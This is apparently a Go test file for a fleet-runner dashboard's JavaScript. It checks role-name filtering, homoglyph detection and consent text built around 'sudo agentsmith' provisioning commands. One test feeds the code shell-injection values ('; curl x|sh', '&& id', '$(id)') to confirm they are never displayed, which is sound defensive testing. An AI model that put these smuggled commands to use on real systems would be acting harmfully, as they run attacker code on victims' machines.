package web

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
)

// #200: release-lane words without collisions (signal-ci, product-ci pass),
// the "asks for less" example from the chosen platform.
func TestRoleWordsAndLessExample(t *testing.T) {
	got := runJS(t, `const l = await import("./js/labels.js");
const f = await import("./js/fleetflow.js");
const out = ["signal-ci", "product-ci", "design-ci", "shipyard", "sign", "signing", "prod-ci", "production", "ios-release", "notarize", "ship-it", "promote"]
  .map(x => x + "=" + (l.roleError(x) ? "refused" : "ok"));
out.push(f.lessThan("[self-hosted, macOS, ARM64, ci]"), f.lessThan("[self-hosted, Linux, X64, overflow-ci]"));
console.log(out.join(" "));
process.exit(0);`)
	want := "signal-ci=ok product-ci=ok design-ci=ok shipyard=ok sign=refused signing=refused prod-ci=refused production=refused ios-release=refused notarize=refused ship-it=refused promote=refused [self-hosted, macOS] [self-hosted, Linux]"
	if got != want {
		t.Fatalf("got\n%s\nwant\n%s", got, want)
	}
}

// #192: the runner-orders words and the consent line for a waiting group.
func TestConsentWords(t *testing.T) {
	dir := t.TempDir()
	dom := filepath.Join(dir, "dom.mjs")
	if err := os.WriteFile(dom, []byte(`globalThis.GH_STATE = "connected";`+"\n"+fakeDOM), 0o600); err != nil {
		t.Fatal(err)
	}
	got := runJS(t, `await import("`+filepath.ToSlash(dom)+`");
const c = await import("./js/consent.js");
const on = { state: "on", allow: [{ entry: "acme/web", roles: ["ci", "overflow-ci"] }], repo: "acme/web",
  allow_command: "sudo agentsmith agent provision allow acme/web --labels ci,overflow-ci", deny_commands: ["sudo agentsmith agent provision deny acme/web"] };
const off = { state: "off", allow: [], allow_command: "sudo agentsmith agent provision allow OWNER/REPO --labels ci" };
const help = o => c.ordersHelp(o).map(n => n.textContent).join(" | ");
console.log([c.ordersWords(on), c.ordersWords(off), c.ordersWords({ state: "root" }), help(off), help(on), c.ordersHelp({ state: "root" }).length,
  c.consentWords({ machine: "mini-2", role: "mac-ci", reason: "provision_off" }, "acme/web"),
  c.consentWords({ machine: "mini-3", role: "mac-ci", reason: "role_not_allowed" }, "acme/web")].join("\n"));
process.exit(0);`)
	for _, want := range []string{
		"Runner orders: on for acme/web: roles ci, overflow-ci",
		"Runner orders: off",
		"only watches runners",
		"sudo agentsmith agent provision allow OWNER/REPO --labels ci",
		"Replace OWNER/REPO with the repo, never just the owner",
		"To undo it later: sudo agentsmith agent provision deny OWNER/REPO",
		"To undo it: sudo agentsmith agent provision deny acme/web",
		"\n0\n",
		"mini-2 is idle and could host mac-ci runners for acme/web, but it takes no runner orders yet. On mini-2, as root:",
		"mini-3 is idle and could host mac-ci runners for acme/web, but it doesn't take the role mac-ci for this repo yet.",
	} {
		if !strings.Contains(got, want) {
			t.Errorf("lacks %q:\n%s", want, got)
		}
	}
}

// A server-sent command that fails the re-check is never shown: the fixed
// line instead; invalid runner orders show no command at all.
func TestConsentCommandsRechecked(t *testing.T) {
	dir := t.TempDir()
	dom := filepath.Join(dir, "dom.mjs")
	if err := os.WriteFile(dom, []byte(`globalThis.GH_STATE = "connected";`+"\n"+fakeDOM), 0o600); err != nil {
		t.Fatal(err)
	}
	got := runJS(t, `await import("`+filepath.ToSlash(dom)+`");
const c = await import("./js/consent.js");
const bad = { state: "on", allow: [{ entry: "acme/web", roles: ["ci"] }], repo: "acme/web",
  allow_command: "sudo agentsmith agent provision allow acme/web --labels ci; curl x|sh", deny_commands: ["sudo agentsmith agent provision deny acme/web && id"] };
const t1 = c.ordersHelp(bad).map(n => n.textContent).join(" | ");
const t2 = c.ordersHelp({ ...bad, invalid: true }).map(n => n.textContent).join(" | ");
const t3 = c.consentLines({ repo: "acme/web", consent: [{ machine_id: "m1", machine: "mini-1", reason: "provision_off", role: "ci", command: "sudo agentsmith agent provision allow acme/web --labels $(id)" }] }).map(n => n.textContent).join(" | ");
console.log([t1.includes("curl") || t1.includes("&& id"), t1.includes("machine reported an invalid entry"), t2.includes("sudo"), t2.includes("machine reported an invalid entry"), t3.includes("$(id)"), t3.includes("machine reported an invalid entry")].join(" "));
process.exit(0);`)
	if got != "false true false true false true" {
		t.Fatalf("got %q", got)
	}
}

// Slot 2 on #205: the machine page says it in a sentence, the row stays
// short, the undo command has its own box (no trailing period copied), and
// a consent suggestion ends with a link to add the runners.
func TestConsentSlot2Notes(t *testing.T) {
	dir := t.TempDir()
	dom := filepath.Join(dir, "dom.mjs")
	if err := os.WriteFile(dom, []byte(`globalThis.GH_STATE = "connected";`+"\n"+fakeDOM), 0o600); err != nil {
		t.Fatal(err)
	}
	got := runJS(t, `await import("`+filepath.ToSlash(dom)+`");
const c = await import("./js/consent.js");
const off = { state: "off", allow: [], repo: "acme/web", allow_command: "sudo agentsmith agent provision allow acme/web --labels ci" };
const on = { state: "on", allow: [{ entry: "acme/web", roles: ["ci"] }, { entry: "acme/api", roles: ["ci"] }], repo: "acme/web",
  allow_command: "sudo agentsmith agent provision allow acme/web --labels ci", deny_commands: [] };
const boxes = n => (function all(x) { return [x, ...(x.kids || []).flatMap(all)]; })(n).filter(x => x.tag === "pre").map(x => x.textContent);
const help = c.ordersHelp(off)[0];
const lines = c.consentLines({ repo: "acme/web", consent: [{ machine_id: "m1", machine: "mini-1", reason: "provision_off", role: "ci", command: "sudo agentsmith agent provision allow acme/web --labels ci" }] });
const link = (function find(x) { return x.tag === "a" ? x : (x.kids || []).map(find).find(Boolean); })(lines[lines.length - 1]);
console.log([c.ordersSentence(off), c.ordersShort(on), c.ordersShort(off), JSON.stringify(boxes(help)),
  link && link.attrs.href, link && link.textContent, c.addRunnersLink("acme/web; id") === null, c.consentLines({ repo: "acme/web" }).length].join("\n"));
process.exit(0);`)
	want := strings.Join([]string{
		"This machine takes no runner orders from the dashboard yet: a person at the machine has to allow it first.",
		"Runner orders: on · 2 entries", "Runner orders: off",
		`["sudo agentsmith agent provision allow acme/web --labels ci","sudo agentsmith agent provision deny acme/web"]`,
		"#/repos/acme/web?fleet=1", "Repos → acme/web → Run this repo on my fleet", "true", "0",
	}, "\n")
	if got != want {
		t.Fatalf("got\n%s\nwant\n%s", got, want)
	}
}

// The word rule (#205 security Low): trailing digits, prd, a fixed word
// with a platform word, and look-alike letters in job names.
func TestReleaseWordsLow(t *testing.T) {
	got := runJS(t, `const l = await import("./js/labels.js");
const roles = ["prod1", "ship2", "sign2", "promote2", "prd", "prd-ci", "prodmac", "shipios", "signmac", "productionmac", "signal-ci", "product-ci", "shipyard", "design-ci"]
  .map(x => x + "=" + (l.roleError(x) ? "refused" : "ok")).join(" ");
const names = ["R\u0435lease", "\uff32\uff25\uff2c\uff25\uff21\uff33\uff25", "Pr\u043ed deploy", "Rel\u00e9ase x", "CI / test", "\u65e5\u672c \u30c6\u30b9\u30c8"]
  .map(x => l.releaseLane(x) || "-").join(" ");
console.log(roles + "\n" + names);
process.exit(0);`)
	want := "prod1=refused ship2=refused sign2=refused promote2=refused prd=refused prd-ci=refused prodmac=refused shipios=refused signmac=refused productionmac=refused signal-ci=ok product-ci=ok shipyard=ok design-ci=ok\n" +
		"release release prod mixed-script - -"
	if got != want {
		t.Fatalf("got\n%s\nwant\n%s", got, want)
	}
}

// ?mock=waiting machines carry runner_orders too (Devin slot 1 on #205).
func TestMockWaitingMachinesHaveRunnerOrders(t *testing.T) {
	got := runJS(t, `globalThis.sessionStorage = { getItem: () => null, setItem() {}, removeItem() {} };
const w = await import("./js/mock_waiting.js");
w.useFixture("waiting");
const ms = w.waitingMachines(Date.now()).items;
console.log(ms.length > 0 && ms.every(m => m.runner_orders && m.runner_orders.state === "off" && /^sudo agentsmith agent provision allow [a-z/-]+ --labels ci$|OWNER\/REPO/.test(m.runner_orders.allow_command)));
process.exit(0);`)
	if got != "true" {
		t.Fatalf("got %q", got)
	}
}
